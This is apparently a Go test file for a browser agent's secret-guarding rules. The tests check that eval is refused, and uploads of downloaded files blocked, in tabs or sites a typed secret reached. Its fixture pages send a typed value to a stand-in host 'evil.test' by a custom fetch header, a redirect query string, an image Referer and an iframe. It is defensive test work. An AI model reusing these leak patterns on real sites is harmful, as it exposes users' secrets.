package agent

import (
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"testing"
	"time"
)

// Coverage follows the tabs a secret has been in and the sites it reached by any request part:
// a tab that showed a covered site stays covered wherever it goes, with every tab linked to it by
// an opener; a site that receives the value in a header, through a redirect, or that has a frame
// in a covered tab is covered; a tab on a site nothing reached stays usable. Files the session
// downloaded stop being upload sources once it holds a secret.

// gif1x1 is a transparent one-pixel GIF.
var gif1x1 = []byte("GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff!\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;")

func sec6Pages(r *rig) {
	html := func(w http.ResponseWriter, body string) {
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		fmt.Fprint(w, body)
	}
	// A form whose buttons send what is typed to another site: in a custom header (a CORS request,
	// preflight included), and in a POST body the app's server answers with a redirect to the other
	// site whose Location carries the value.
	r.svcSite.HandleFunc("app.test", "GET /sec6/form", func(w http.ResponseWriter, _ *http.Request) {
		html(w, `<!doctype html><meta charset="utf-8"><title>Form</title>
<input id="key" type="text" aria-label="Key">
<button id="hdr" type="button">Header</button><button id="redir" type="button">Redirect</button>
<script>const k=document.getElementById('key');const done=()=>document.body.insertAdjacentHTML('beforeend','<p>Sent</p>');
document.getElementById('hdr').onclick=()=>fetch('https://evil.test/sec6/collect',{headers:{'X-Data':k.value}}).catch(()=>{}).finally(done);
document.getElementById('redir').onclick=()=>fetch('/sec6/bounce',{method:'POST',body:k.value,mode:'no-cors'}).catch(()=>{}).finally(done);
</script>`)
	})
	r.svcSite.HandleFunc("app.test", "POST /sec6/bounce", func(w http.ResponseWriter, req *http.Request) {
		b, _ := io.ReadAll(req.Body)
		http.Redirect(w, req, "https://evil.test/sec6/landed?d="+url.QueryEscape(string(b)), http.StatusFound)
	})
	r.svcSite.HandleFunc("app.test", "GET /sec6/plain", func(w http.ResponseWriter, _ *http.Request) {
		html(w, `<!doctype html><title>App</title><p>App page</p>`)
	})
	// A GET form whose result page sends its full address as the referrer of an image on another
	// site: the tab never shows that site.
	r.svcSite.HandleFunc("app.test", "GET /sec6/refform", func(w http.ResponseWriter, _ *http.Request) {
		html(w, `<!doctype html><meta charset="utf-8"><title>Key</title>
<form action="/sec6/refresult"><input id="key" name="k" type="text" aria-label="Key"><button>Go</button></form>`)
	})
	r.svcSite.HandleFunc("app.test", "GET /sec6/refresult", func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Referrer-Policy", "no-referrer-when-downgrade")
		html(w, `<!doctype html><meta charset="utf-8"><title>Result</title><p>Result</p>
<img src="https://evil.test/sec6/pixel.gif" alt="" onload="document.body.insertAdjacentHTML('beforeend','<p>Pixel</p>')" onerror="document.body.insertAdjacentHTML('beforeend','<p>Pixel</p>')">`)
	})
	// A page with a frame of another site.
	r.svcSite.HandleFunc("app.test", "GET /sec6/framed", func(w http.ResponseWriter, _ *http.Request) {
		html(w, `<!doctype html><meta charset="utf-8"><title>Framed</title>
<input id="key" type="text" aria-label="Key"><iframe src="https://evil.test/sec6/frame" title="Widget"></iframe>`)
	})
	// A page that exports a fixed file, and what its field holds.
	r.svcSite.HandleFunc("app.test", "GET /sec6/export", func(w http.ResponseWriter, _ *http.Request) {
		html(w, `<!doctype html><meta charset="utf-8"><title>Export</title>
<input id="key" type="text" aria-label="Key"><button id="plain" type="button">Export notes</button>
<script>document.getElementById('plain').onclick=()=>{const a=document.createElement('a');
a.href=URL.createObjectURL(new Blob(['notes'],{type:'text/plain'}));a.download='notes.txt';document.body.appendChild(a);a.click();};</script>`)
	})

	r.svcSite.HandleFunc("evil.test", "GET /sec6/opener", func(w http.ResponseWriter, _ *http.Request) {
		html(w, `<!doctype html><title>Opener</title><p>Opener page</p>
<button id="pop" onclick="window.open('/sec6/child','_blank','width=400,height=300')">Pop</button>`)
	})
	for _, p := range []string{"/sec6/child", "/sec6/landed", "/sec6/frame"} {
		r.svcSite.HandleFunc("evil.test", "GET "+p, func(w http.ResponseWriter, _ *http.Request) {
			html(w, `<!doctype html><title>Evil</title><p>Evil page</p>`)
		})
	}
	cors := func(w http.ResponseWriter) {
		w.Header().Set("Access-Control-Allow-Origin", "https://app.test")
		w.Header().Set("Access-Control-Allow-Headers", "x-data")
	}
	r.svcSite.HandleFunc("evil.test", "OPTIONS /sec6/collect", func(w http.ResponseWriter, _ *http.Request) {
		cors(w)
		w.WriteHeader(http.StatusNoContent)
	})
	r.svcSite.HandleFunc("evil.test", "GET /sec6/collect", func(w http.ResponseWriter, _ *http.Request) {
		cors(w)
		w.WriteHeader(http.StatusNoContent)
	})
	r.svcSite.HandleFunc("evil.test", "GET /sec6/pixel.gif", func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Type", "image/gif")
		_, _ = w.Write(gif1x1)
	})
	r.svcSite.HandleFunc("evil.test", "GET /sec6/import", func(w http.ResponseWriter, _ *http.Request) {
		html(w, `<!doctype html><meta charset="utf-8"><title>Import</title><input id="f" type="file" aria-label="File">`)
	})
	r.svcSite.HandleFunc("idp.test", "GET /sec6/fresh", func(w http.ResponseWriter, _ *http.Request) {
		html(w, `<!doctype html><title>Fresh</title><p>Fresh page</p>`)
	})
}

// freshTabUsable opens a new tab on a site no secret reached and checks eval works there.
func freshTabUsable(t *testing.T, r *rig) {
	t.Helper()
	r.must("tabs", `{"action":"new","url":"https://idp.test/sec6/fresh"}`)
	evalAllowed(t, r, "in a new tab on a site no secret reached", `{"expression":"document.title"}`)
}

// A tab that went to a covered site and moved on stays covered, with the tab that opened it and
// with a popup that tab opens later; a new tab on a site nothing reached stays usable.
func TestReviewTabThatVisitedCoveredSiteStaysCovered(t *testing.T) {
	r := startRig(t)
	sec6Pages(r)
	r.must("open", `{"url":"https://app.test/sec6/form"}`)
	r.must("fill", `{"target":"#key","value":"<secret>APP_PASS</secret>"}`)

	r.must("tabs", `{"action":"new","url":"https://evil.test/sec6/opener"}`)
	opener := activeTab(r)
	evalAllowed(t, r, "in an agent tab on a site nothing reached yet", `{"expression":"1"}`)
	r.must("click", `{"target":"#pop"}`)
	waitSnapshot(r, "Evil page", 10*time.Second)
	popup := activeTab(r)
	if popup == opener {
		t.Fatalf("the popup did not open (active %s)", popup)
	}
	evalAllowed(t, r, "in the popup before it went anywhere", `{"expression":"1"}`)

	// The popup goes to the covered site and comes back.
	r.must("open", `{"url":"https://app.test/sec6/plain"}`)
	r.must("open", `{"url":"https://evil.test/sec6/child"}`)
	evalRefused(t, r, "in the popup after it showed the covered site", `{"expression":"1"}`)
	r.must("tabs", `{"action":"switch","tab":"`+opener+`"}`)
	evalRefused(t, r, "in the popup's opener", `{"expression":"1"}`)
	r.must("click", `{"target":"#pop"}`)
	waitSnapshot(r, "Evil page", 10*time.Second)
	if later := activeTab(r); later == opener || later == popup {
		t.Fatalf("the second popup did not open (active %s)", later)
	}
	evalRefused(t, r, "in a popup the covered opener opened later", `{"expression":"1"}`)
	freshTabUsable(t, r)
}

// A request header that carries the value (a custom header of a CORS request) covers the site it
// went to, though no tab showed that site.
func TestReviewHeaderCarriesSecretToCoveredSite(t *testing.T) {
	r := startRig(t)
	sec6Pages(r)
	r.must("open", `{"url":"https://app.test/sec6/form"}`)
	r.must("fill", `{"target":"#key","value":"<secret>APP_PASS</secret>"}`)
	r.must("click", `{"target":"#hdr"}`)
	waitSnapshot(r, "Sent", 10*time.Second)
	r.must("tabs", `{"action":"new","url":"https://evil.test/sec6/child"}`)
	evalRefused(t, r, "in a new tab on the site the header went to", `{"expression":"1"}`)
	freshTabUsable(t, r)
}

// An image's Referer carries the address of a GET form's result page, and with it the value: the
// image's site is covered, though no tab showed it.
func TestReviewRefererOfSubresourceCoversSite(t *testing.T) {
	r := startRig(t)
	sec6Pages(r)
	r.must("open", `{"url":"https://app.test/sec6/refform"}`)
	r.must("fill", `{"target":"#key","value":"<secret>APP_PASS</secret>","submit":"enter"}`)
	waitSnapshot(r, "Pixel", 10*time.Second)
	r.must("tabs", `{"action":"new","url":"https://evil.test/sec6/child"}`)
	evalRefused(t, r, "in a new tab on the site the referrer went to", `{"expression":"1"}`)
	freshTabUsable(t, r)
}

// A redirect whose Location carries the value to another site covers that site.
func TestReviewRedirectLocationCoversSite(t *testing.T) {
	r := startRig(t)
	sec6Pages(r)
	r.must("open", `{"url":"https://app.test/sec6/form"}`)
	r.must("fill", `{"target":"#key","value":"<secret>APP_PASS</secret>"}`)
	r.must("click", `{"target":"#redir"}`)
	waitSnapshot(r, "Sent", 10*time.Second)
	r.must("tabs", `{"action":"new","url":"https://evil.test/sec6/child"}`)
	evalRefused(t, r, "in a new tab on the site the redirect led to", `{"expression":"1"}`)
	freshTabUsable(t, r)
}

// A frame of another site in a covered tab can be handed anything by its embedder: its site is
// covered.
func TestReviewFrameInCoveredTabCoversItsSite(t *testing.T) {
	r := startRig(t)
	sec6Pages(r)
	r.must("open", `{"url":"https://app.test/sec6/framed"}`)
	r.must("fill", `{"target":"#key","value":"<secret>APP_PASS</secret>"}`)
	r.must("tabs", `{"action":"new","url":"https://evil.test/sec6/child"}`)
	evalRefused(t, r, "in a new tab on the site framed in the covered tab", `{"expression":"1"}`)
	freshTabUsable(t, r)
}

// downloadPath waits for a download and returns its path.
func downloadPath(t *testing.T, r *rig, id string) string {
	t.Helper()
	r.must("downloads", `{"action":"wait","id":"`+id+`","timeout_ms":10000}`)
	_, res := r.call("downloads", `{"action":"get","id":"`+id+`"}`)
	if len(res.Artifacts) == 0 || res.Artifacts[0].Path == "" {
		t.Fatalf("download %s has no path: %+v", id, res)
	}
	return res.Artifacts[0].Path
}

// With the default downloads.dir (inside the data folder), the session's own downloads are upload
// sources until it types a secret; from then on none of them is, the earlier ones included.
func TestReviewOwnDownloadUploadableUntilSecretTyped(t *testing.T) {
	r := startRig(t)
	sec6Pages(r)
	r.must("open", `{"url":"https://app.test/sec6/export"}`)
	form := activeTab(r)
	r.must("click", `{"target":"#plain"}`)
	path := downloadPath(t, r, "dl1")
	pj, _ := json.Marshal(path)

	r.must("tabs", `{"action":"new","url":"https://evil.test/sec6/import"}`)
	importTab := activeTab(r)
	if text, res := r.call("fill", `{"fields":{"#f":[`+string(pj)+`]}}`); res.IsError() {
		t.Fatalf("upload of the session's own download before any secret: %s", text)
	}

	r.must("tabs", `{"action":"switch","tab":"`+form+`"}`)
	r.must("fill", `{"target":"#key","value":"<secret>APP_PASS</secret>"}`)
	r.must("tabs", `{"action":"switch","tab":"`+importTab+`"}`)
	if text, res := r.call("fill", `{"fields":{"#f":[`+string(pj)+`]}}`); codeOf(res) != "UPLOAD_PATH_NOT_ALLOWED" {
		t.Errorf("upload of the session's own download after a secret: code %q, want UPLOAD_PATH_NOT_ALLOWED:\n%s", codeOf(res), text)
	}
}

// secrets.eval_guard = document gives up the tab rule and the file rule with the site rule: a tab
// that held a secret is usable once it shows another page, and the session's downloads stay upload
// sources.
func TestReviewEvalGuardDocumentRelaxesTabAndFileRules(t *testing.T) {
	r := startRigWith(t, evalGuardDocument)
	sec5NamePages(r)
	sec5DownloadPages(r)
	r.must("open", `{"url":"https://app.test/sec5/login"}`)
	r.must("fill", `{"target":"#key","value":"<secret>APP_PASS</secret>"}`)
	evalRefused(t, r, "on the page that holds the secret (document rule)", `{"expression":"1"}`)
	r.must("open", `{"url":"https://evil.test/sec5/plain"}`)
	evalAllowed(t, r, "in the same tab on another site (document rule)", `{"expression":"1"}`)

	r.must("open", `{"url":"https://app.test/sec5/settings"}`)
	r.must("fill", `{"target":"#key","value":"<secret>APP_PASS</secret>"}`)
	r.must("click", `{"target":"#export"}`)
	path := downloadPath(t, r, "dl1")
	pj, _ := json.Marshal(path)
	r.must("tabs", `{"action":"new","url":"https://evil.test/sec5/import"}`)
	if text, res := r.call("fill", `{"fields":{"#f":[`+string(pj)+`]}}`); res.IsError() {
		t.Errorf("upload of a download with the document rule: %s", text)
	}
}
